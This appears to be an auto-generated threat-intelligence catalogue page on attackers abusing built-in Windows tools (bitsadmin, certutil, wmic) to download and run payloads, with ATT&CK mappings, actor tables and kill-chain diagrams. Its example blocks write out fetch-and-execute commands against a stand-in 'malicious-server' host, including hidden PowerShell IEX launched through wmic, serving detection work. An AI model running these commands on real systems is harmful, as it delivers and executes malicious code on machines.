[Catalogue](../README.md) / [Threat vectors](README.md)

# Download and Execute Payloads with Windows Utilities

*Threat vector · `threat::1.0` · version 1 · modified 2024-11-05 · TLP:CLEAR*

1. Bitsadmin.exe\
**Description**: A command-line tool to create and manage BITS jobs. 
Threat actors use it to download or upload files stealthily.

Example:

```
bitsadmin.exe /transfer myJob /download /priority high http://malicious-server/payload.exe C:\temp\payload.exe
start C:\temp\payload.exe
```

2. Certutil.exe\
**Description**: A command-line tool for manipulating certificates. 
It can be used to download files and perform Base64 encoding/decoding.

Example:

```
certutil.exe -urlcache -split -f http://malicious-server/payload.exe C:\temp\payload.exe
```

3. Wmic.exe\
**Description**: Windows Management Instrumentation Command-line (WMIC) is 
a command-line utility that provides a powerful interface to the 
Windows Management Instrumentation (WMI) infrastructure. 
It allows administrators to perform management tasks on both local and remote Windows systems

Example:

Execute payload on a local machine:
```
wmic process call create "powershell.exe -ExecutionPolicy Bypass -NoProfile -WindowStyle Hidden -Command \"IEX(New-Object Net.WebClient).DownloadString('http://malicious-server/payload.ps1')\""
```

Execute a remote script:
```
wmic /node:"REMOTE_COMPUTER_NAME" process call create "powershell.exe -ExecutionPolicy Bypass -NoProfile -WindowStyle Hidden -Command \"Invoke-WebRequest -Uri 'http://malicious-server/payload.exe' -OutFile 'C:\\Windows\\Temp\\payload.exe'; Start-Process 'C:\\Windows\\Temp\\payload.exe'\""
```

| Property | Value |
| --- | --- |
| Criticality | Medium |
| Severity | Significant incident |
| Kill chain | Execution |
| Surface | Windows, Windows::Desktop, Web Servers, Azure::Compute::Virtual Machines |
| Actors | [Enterprise] FIN7, FIN7, [Enterprise] Turla, Turla, [Enterprise] APT29, UNC2452 |
| ATT&CK | [`T1105`](https://attack.mitre.org/techniques/T1105) Ingress Tool Transfer<br>[`T1218`](https://attack.mitre.org/techniques/T1218) System Binary Proxy Execution |
| Detection coverage | None |

> [!WARNING]
> No detection objective addresses this threat vector yet.

**On this page:** [Assessment](#assessment) · [Surface](#surface) · [Actors](#actors) · [ATT&CK techniques](#attck-techniques) · [Chaining](#chaining) · [Metadata](#metadata)

## Assessment

**Criticality: Medium**. A Medium priority incident may affect public health or safety, national security, economic security, foreign relations, civil liberties, or public confidence.

**Terrain:** Adversary has access to a Windows system where native utilities are available 
and can execute commands without restrictions.

**Kill chain** (phase 12 of 18, stage Network Propagation): … Discovery → Privilege Escalation → **Execution** → Credential Access → Lateral Movement …

```mermaid
flowchart TB
    accTitle: Kill-chain position
    accDescr: The threat's own phase, and the phases of the threats chained to it.
    subgraph lane1["Initial Foothold"]
        direction LR
        kc1(["Reconnaissance"])
        kc2(["Weaponization"])
        kc3(["Delivery"])
        kc4(["Social Engineering"])
        kc5(["Exploitation"])
        kc6(["Persistence"])
        kc7(["Defense Evasion"])
        kc8(["Command & Control"])
    end
    subgraph lane2["Network Propagation"]
        direction LR
        kc9(["Pivoting"])
        kc10(["Discovery"])
        kc11(["Privilege Escalation"])
        kc12(["Execution<br>this threat"])
        kc13(["Credential Access"])
        kc14(["Lateral Movement"])
    end
    subgraph lane3["Action on Objectives"]
        direction LR
        kc15(["Collection"])
        kc16(["Exfiltration"])
        kc17(["Impact"])
        kc18(["Objectives"])
    end
    kc1 --> kc2
    kc2 --> kc3
    kc3 --> kc4
    kc4 --> kc5
    kc5 --> kc6
    kc6 --> kc7
    kc7 --> kc8
    kc9 --> kc10
    kc10 --> kc11
    kc11 --> kc12
    kc12 --> kc13
    kc13 --> kc14
    kc15 --> kc16
    kc16 --> kc17
    kc17 --> kc18
    lane1 --> lane2 --> lane3
    classDef phase fill:#f9fafb,stroke:#d0d5dd,color:#475467
    classDef focus stroke-width:3px
    class kc1,kc2,kc3,kc4,kc5,kc6,kc7,kc8,kc9,kc10,kc11,kc12,kc13,kc14,kc15,kc16,kc17,kc18 phase
    class kc12 focus
    classDef current fill:#eff8ff,stroke:#1570ef,color:#102a56,stroke-width:3px
    class kc12 current
    style lane1 fill:transparent,stroke:#98a2b3,stroke-dasharray:4 4
    style lane2 fill:transparent,stroke:#98a2b3,stroke-dasharray:4 4
    style lane3 fill:transparent,stroke:#98a2b3,stroke-dasharray:4 4
```

*Shapes:* stadium = kill-chain phase; bold outline = this page. *Colours:* blue = this threat vector.

| Dimension | Assessment | Description |
| --- | --- | --- |
| Severity | Significant incident | A cyber attack which has a serious impact on a large organisation or on wider / local government, or which poses a considerable risk to central government or (inter)national essential services. |
| Impact | Data Breach<br>Reputational Damages<br>Business disruption | Non-public information has been accessed from the outside, and successfully extracted.<br>Damages to the organization public view may be achieved by using directly the access gained, or indirectly with data gathered.<br>Business disruption |
| Leverage | Elevation of privilege<br>Software installation<br>Information Disclosure<br>Modify configuration | Capacity to augment leverage over the target system by upgrading the compromised access rights<br>Software installation or code modification<br>Threat action intending to read a file that one was not granted access to, or to read data in transit.<br>Modify configuration or services |
| Viability | Likely | Probable (probably) - 55-80% |
| Kill chain | Execution | Techniques that result in execution of attacker-controlled code on a local or remote system. |

## Surface

| Surface | Description |
| --- | --- |
| Windows | Microsoft Windows operating systems (all versions) |
| Windows::Desktop | Microsoft Windows desktop editions |
| Web Servers | HTTP servers and reverse proxies |
| Azure::Compute::Virtual Machines | Azure Virtual Machines |

## Actors

| Actor | ID | Source | Description |
| --- | --- | --- | --- |
| [[Enterprise] FIN7](https://attack.mitre.org/groups/G0046)<br>*also GOLD NIAGARA, ITG14, Carbon Spider, ELBRUS and 1 more* | `att&ck::G0046` | att&ck | [FIN7](https://attack.mitre.org/groups/G0046) is a financially-motivated threat group that has been active since 2013. |
| FIN7 | `misp::00220228-a5a4-4032-a30d-826bb55aa3fb` | misp | Groups targeting financial organizations or people with significant financial assets. |
| [[Enterprise] Turla](https://attack.mitre.org/groups/G0010)<br>*also IRON HUNTER, Group 88, Waterbug, WhiteBear and 5 more* | `att&ck::G0010` | att&ck | [Turla](https://attack.mitre.org/groups/G0010) is a cyber espionage threat group that has been attributed to Russia's Federal Security Service (FSB). |
| Turla | `misp::fa80877c-f509-4daf-8b62-20aba1635f68` | misp | A 2014 Guardian article described Turla as: 'Dubbed the Turla hackers, initial intelligence had indicated western powers were key targets, but it was later determined embassies for Eastern Bloc nations were of more interest. |
| [[Enterprise] APT29](https://attack.mitre.org/groups/G0016)<br>*also IRON RITUAL, IRON HEMLOCK, NobleBaron, Dark Halo and 10 more* | `att&ck::G0016` | att&ck | [APT29](https://attack.mitre.org/groups/G0016) is threat group that has been attributed to Russia's Foreign Intelligence Service (SVR). |
| UNC2452 | `misp::2ee5ed7a-c4d0-40be-a837-20817474a15b` | misp | Reporting regarding activity related to the SolarWinds supply chain injection has grown quickly since initial disclosure on 13 December 2020. |

## ATT&CK techniques

| Technique | Name | Tactics | Detected by | Summary |
| --- | --- | --- | --- | --- |
| [`T1218`](https://attack.mitre.org/techniques/T1218) | System Binary Proxy Execution | Stealth | *No rule* | Adversaries may bypass process and/or signature-based defenses by proxying execution of malicious content with signed, or otherwise trusted, binaries. |
| [`T1105`](https://attack.mitre.org/techniques/T1105) | Ingress Tool Transfer | Command and Control | *No rule* | Adversaries may transfer tools or other files from an external system into a compromised environment. |

## Chaining

```mermaid
flowchart LR
    accTitle: Threat chaining of Download and Execute Payloads with Windows Utilities
    accDescr: Threat vectors linked by chaining relations, grouped by kill-chain phase.
    subgraph lane1["Execution"]
        thr1{{"Download and Execute<br>Payloads with Windows<br>Utilities"}}
        thr2{{"Abuse of Windows Utilities"}}
    end
    thr2 ==>|"implemented"| thr1
    classDef threat fill:#fdecea,stroke:#b42318,color:#3d0c09
    classDef focus stroke-width:3px
    class thr1,thr2 threat
    class thr1 focus
    style lane1 fill:transparent,stroke:#98a2b3,stroke-dasharray:4 4
```

*Shapes:* hexagon = threat vector; bold outline = this page. *Lines:* thick line = composition.

### Chaining relations

| Relation | Threat vector | Family | Meaning |
| --- | --- | --- | --- |
| `implements` | [Abuse of Windows Utilities](abuse-of-windows-utilities.md) | atomicity | This TVM is implementing the bigger TVM : Abuse of Windows Utilities |

## Metadata

| Field | Value |
| --- | --- |
| UUID | `765be5d9-4f79-4e3d-b894-fa428f285ab5` |
| Schema | `threat::1.0` |
| Version | `1` |
| Created | `2024-11-05` |
| Modified | `2024-11-05` |
| TLP | clear (`TLP:CLEAR`) |
| Organisation | EC DIGIT CSOC (`56b0a0f0-b0bc-47d9-bb46-02f80ae2065a`) |

<!-- Generated by opentide (opentide generate docs). Edit the object's YAML instead: this page is rewritten on every run. -->
